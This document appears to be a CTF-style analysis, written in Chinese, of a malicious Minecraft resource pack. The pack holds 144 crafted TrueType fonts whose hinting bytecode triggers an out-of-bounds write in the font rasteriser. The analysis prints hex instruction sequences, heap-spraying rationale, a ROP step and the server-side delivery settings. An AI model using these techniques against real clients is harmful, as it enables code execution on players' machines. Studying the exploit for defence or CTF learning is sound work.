# minecraft2shell resource-pack.zip 逐表实测

语料：`/root/absorb/mc2shell/repo/resource-pack.zip`（289 项，2 类文件各 144 个 + `pack.mcmeta`）。

## 1. 包的组成

| 项 | 数量/值 |
|---|---|
| 总条目 | 289 |
| `assets/ctf/font/deferred-NNN.json` | 144（000–143） |
| `assets/ctf/font/deferred-NNN.ttf` | 144 |
| `pack.mcmeta` | `min_format=97`、`max_format=97`、description `Deferred C104 144-face self-adjacent pulse` |

每个 JSON：

```json
{"providers":[
  {"type":"space","advances":{"A":64.0,"F":64.0,"G":64.0}},
  {"type":"ttf","file":"ctf:deferred-000.ttf","shift":[0.0,0.0],"size":1.0,"oversample":1.0}
]}
```

## 2. TTF 表结构（全部 144 个 face 一致，除 `head`/`name`）

| 表 | 长度 | 说明 |
|---|---|---|
| `cmap` | 64 | format 4；段 0x40–0x41（@/A，delta 0 → .notdef）、0x46–0x47（F/G → glyph 7/8） |
| `glyf` | 726 | 9 个 glyph |
| `head` | 54 | `indexToLocFormat` 短格式；144 份仅 checksum/name 变 |
| `maxp` | 32 | v1.0 |
| `fpgm` | 10,426 | 全部 face 同一份（md5 `b75360d21e068bdc73714cb779df19e0`） |
| `prep` | 4 | `b1 04 03 8e` = PUSHW[1] 4,3; INSTCTRL |
| `name` | 变长 | 每个 face 不同字体名 |

`maxp` 实测：

```
numGlyphs=9  maxPoints=100  maxContours=1  maxCompPoints=66  maxCompContours=3
maxZones=2   maxTwilight=0  maxStorage=16384  maxFunctionDefs=0
maxInstructionDefs=1  maxStackElements=8192  maxSizeInstr=10426
maxCompElements=2  maxCompDepth=3
```

## 3. glyph 明细

| glyph | contours | 结构 | 指令 |
|---|---|---|---|
| 0 | 1 | 简单，4 点，48×64 bbox | — |
| 1 | 1 | 简单，297×80，100 个真实点（不被复合引用，只撑 `maxp.maxPoints=100`） | — |
| 2 | 1 | 简单，1 点，零尺寸 | — |
| 3 | 1 | 简单，64 点，189×80 | — |
| 4 | -1 | 复合：1 个组件 → glyph 2 | 51 B，见下 |
| 5 | -1 | 复合：组件 glyph 2 + glyph 4 | 1 B（`01` = SVTCA[1]） |
| 6 | -1 | 复合：组件 glyph 3 + glyph 5 | — |
| 7 | 1 | 简单，4 点，1024×1024 | — |
| 8 | 1 | 简单，4 点，1024×1024 | — |

加载 glyph 6 的 zone 拼装：glyph 3（64 点）→ glyph 5 的组件 glyph 2（1 点）→ 进入 glyph 4 时 `start_point = 65`，`cur = P + 0x208`。`maxp.maxPoints=100` 决定点缓冲按 104 点（100 + 4 phantom = 0x340 字节）分配；SHZ 用 `contours[]` 的绝对端点算出 66 的循环上限，从 `P+0x208` 扫到 `P+0x410`，越过分配尾 `P+0x340`。

glyph 4 指令（hex）：

```
01 b0 00 b0 01 20 60 20 60 20 60 20 60 20 60 20 60 20 60 48
b0 01 36
01 b0 00 b0 01 20 60 20 60 20 60 20 60 20 60 20 60 20 60 65 48
b0 01 36
b1 00 00 48
```

解码：`SVTCA[1]`；构造 0 与 128（`DUP/ADD` 七次 = ×128）；`SCFS` 设点 0 坐标；`PUSHB 1` + `SHZ`（zone=1）；再来一遍并用 `NEG`（`0x65`）取负；最后一次 `SCFS` 收尾。**两次 SHZ zone=1 就是越界扫写的入口。**

## 4. fpgm 统计（10,426 B / 2,100 条指令）

| opcode | 次数 | 备注 |
|---|---|---|
| PUSHW（0xB8–0xBF） | 482 | 主要是 B8（1 个 word） |
| ADD（0x60） | 360 | 大量地址/常量运算 |
| DUP（0x20） | 263 | 常量倍增 |
| PUSHB（0xB0–0xB7） | 169 | |
| SWAP（0x23） | 136 | |
| MUL（0x63） | 122 | |
| RS（0x43） | 102 | 读持久存储 |
| WS（0x42） | 86 | 写持久存储 |
| GC（0x46/0x47） | 85 | 读解释器/字形状态 |
| SCFS（0x48） | 8 | 写坐标（最终用于改回调） |
| SHPIX（0x38） | 8 | 修复堆/上下文字段 |
| IDEF（0x89） | 1 | 绑定 opcode `0x36`（SHZ） |
| SZP0（0x13） | 1 | 设 zone 0 |

fpgm 前 32 字节：

```
b0 36 89 22 01 b0 1c 46 b0 00 23 48 b0 5d 46 b0 02 23 48
00 b0 1c 46 b0 01 23 48 b0 5d 46 b0 03
```

`b0 36`（PUSHB 0x36）+ `89`（IDEF）——第一件事就是给 SHZ 注册恢复函数；`22`（CLEAR）清栈后开始读 `GC` 值。

## 5. 144 个 face 的差异

- `fpgm`：144/144 完全相同。
- `glyf`：完全相同（同长度同内容）。
- `head`：仅 `checkSumAdjustment` 随 `name` 变化。
- `name`：字体名不同，保证 FontManager 建出独立 `FT_Face`，各占一份堆。

意图：同样字节码重复 144 次，固定顺序轮询，提高"点缓冲后紧跟 `TT_ExecContextRec`"这一分配落位的命中率。

## 6. 触发字形与 codepoint

- actionbar 文本 `F` → cmap 命中 glyph 7；`A` → .notdef（glyph 0）；`G` → glyph 8。
- F/G 的 glyph 本身是空壳，真正执行 hinting 的是复合字形链（4/5/6）在字体 build/reload 时的加载。
- 每个 face 的 `F` 触发一次 `WS` 分配 16,384 cell 持久存储；全部 face 完成后 `A` 阶段写入 ROP 数据。

## 7. 与上游 PoC 的对应

- `poc.py` 的 `PACK_SHA1` 必须等于 zip 字节的 SHA-1（大写）。
- `resource-pack-id` 每次随机 UUID，只影响客户端缓存键。
- 客户端 `options.txt` 写 `version:5023`，`servers.dat` 里 `acceptTextures=1`。
- 服务器 `require-resource-pack=true` + HTTP 8766 端口发送 zip；RCON 25575 只用于 `title` 命令。
